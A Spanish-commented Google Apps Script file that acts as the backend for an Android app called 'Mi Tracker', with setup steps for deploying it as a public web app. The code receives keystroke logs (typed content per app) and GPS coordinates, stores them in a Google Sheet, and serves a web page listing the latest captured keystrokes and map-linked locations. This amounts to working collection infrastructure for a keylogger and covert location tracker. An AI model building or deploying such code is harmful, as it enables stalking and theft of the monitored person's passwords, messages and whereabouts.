/**
 * Endpoint gratuito para "Mi Tracker" usando Google Apps Script + Google Sheets.
 *
 * CÓMO INSTALAR (5 minutos):
 * 1. Ve a https://script.google.com  →  "Nuevo proyecto".
 * 2. Borra el contenido y pega TODO este archivo.
 * 3. Cambia TOKEN por tu secreto (p. ej. "miClave123").
 * 4. Pulsa "Guardar" y ejecuta una vez la función `setup` (autoriza permisos).
 * 5. "Implementar" → "Nueva implementación" → tipo "Aplicación web":
 *      - Ejecutar como: Tú
 *      - Quién tiene acceso: Cualquier persona
 * 6. Copia la URL que aparece (termina en /exec).
 * 7. En la app Android, pon en "URL de tu servidor":
 *      https://script.google.com/macros/s/XXXX/exec?token=TU_SECRETO
 *
 * Los datos quedan en una hoja "Mi Tracker datos" creada automáticamente
 * (el enlace está en drive.google.com), con pestañas "teclado" y "gps".
 * También puedes abrir la URL en el navegador para ver los últimos registros.
 */

var TOKEN = 'CAMBIAME'; // cambia esto

function setup() {
  // Ejecutar esta función una vez para crear la hoja y autorizar.
  getOrCreateSheet_();
}

function doPost(e) {
  try {
    if (!checkToken_(e)) return json_({ ok: false, error: 'token invalido' }, 403);

    var data = JSON.parse(e.postData.contents);
    var ss = getOrCreateSheet_();
    var keysSheet = getSheet_(ss, 'teclado', ['fecha', 'aplicacion', 'contenido']);
    var gpsSheet = getSheet_(ss, 'gps', ['fecha', 'lat', 'lon', 'acc']);

    var n = 0;
    var keysRows = [];
    (data.teclado || []).forEach(function (k) {
      keysRows.push([k.fecha || '', k.aplicacion || '', k.contenido || '']);
      n++;
    });
    appendRows_(keysSheet, keysRows);

    var gpsRows = [];
    (data.gps || []).forEach(function (g) {
      gpsRows.push([g.fecha || '', g.lat || 0, g.lon || 0, g.acc || 0]);
      n++;
    });
    appendRows_(gpsSheet, gpsRows);

    return json_({ ok: true, registros: n });
  } catch (err) {
    return json_({ ok: false, error: String(err) }, 500);
  }
}

function doGet(e) {
  if (!checkToken_(e)) return ContentService.createTextOutput('Token invalido').setMimeType(ContentService.MimeType.TEXT);

  var html = HtmlService.createTemplateFromString(VIEWER_HTML);
  var ss = getOrCreateSheet_();
  html.teclado = lastRows_(getSheet_(ss, 'teclado', ['fecha', 'aplicacion', 'contenido']), 100);
  html.gps = lastRows_(getSheet_(ss, 'gps', ['fecha', 'lat', 'lon', 'acc']), 100);
  html.base = ScriptApp.getService().getUrl();
  return html.evaluate().setTitle('Mi Tracker - Registros');
}

// ---------------- utilidades ----------------

function checkToken_(e) {
  return (e.parameter.token || '') === TOKEN;
}

function getOrCreateSheet_() {
  var props = PropertiesService.getScriptProperties();
  var id = props.getProperty('SHEET_ID');
  if (id) return SpreadsheetApp.openById(id);
  var ss = SpreadsheetApp.create('Mi Tracker datos');
  props.setProperty('SHEET_ID', ss.getId());
  return ss;
}

function getSheet_(ss, name, headers) {
  var sheet = ss.getSheetByName(name);
  if (!sheet) {
    sheet = ss.insertSheet(name);
    sheet.appendRow(headers);
  }
  return sheet;
}

function appendRows_(sheet, rows) {
  if (!rows.length) return;
  var last = sheet.getLastRow();
  sheet.getRange(last + 1, 1, rows.length, rows[0].length).setValues(rows);
}

function lastRows_(sheet, max) {
  var last = sheet.getLastRow();
  if (last < 2) return [];
  var start = Math.max(2, last - max + 1);
  return sheet.getRange(start, 1, last - start + 1, sheet.getLastColumn()).getValues();
}

function json_(obj) {
  return ContentService.createTextOutput(JSON.stringify(obj)).setMimeType(ContentService.MimeType.JSON);
}

var VIEWER_HTML = [
  '<!DOCTYPE html><html lang="es"><head><meta charset="utf-8">',
  '<meta name="viewport" content="width=device-width, initial-scale=1">',
  '<title>Mi Tracker - Registros</title>',
  '<style>body{font-family:system-ui,sans-serif;max-width:900px;margin:20px auto;padding:0 12px}',
  'table{width:100%;border-collapse:collapse;font-size:.85rem;margin-bottom:24px}',
  'th,td{border:1px solid #ddd;padding:6px;text-align:left;vertical-align:top}',
  'th{background:#f2f2f2}.cont{white-space:pre-wrap;word-break:break-word}',
  'a{color:#1B5E20}</style></head><body>',
  '<h2>Teclado (ultimos ' + '<?= teclado.length ?>' + ')</h2>',
  '<table><tr><th>Fecha</th><th>App</th><th>Contenido</th></tr>',
  '<? for (var i = 0; i < teclado.length; i++) { ?>',
  '<tr><td><?= teclado[i][0] ?></td><td><?= teclado[i][1] ?></td><td class="cont"><?= teclado[i][2] ?></td></tr>',
  '<? } ?></table>',
  '<h2>GPS (ultimos ' + '<?= gps.length ?>' + ')</h2>',
  '<table><tr><th>Fecha</th><th>Ubicacion</th></tr>',
  '<? for (var j = 0; j < gps.length; j++) { ?>',
  '<tr><td><?= gps[j][0] ?></td><td><a href="https://maps.google.com/?q=<?= gps[j][1] ?>,<?= gps[j][2] ?>" target="_blank"><?= gps[j][1] ?>, <?= gps[j][2] ?></a> (prec. <?= gps[j][3] ?> m)</td></tr>',
  '<? } ?></table></body></html>'
].join('\n');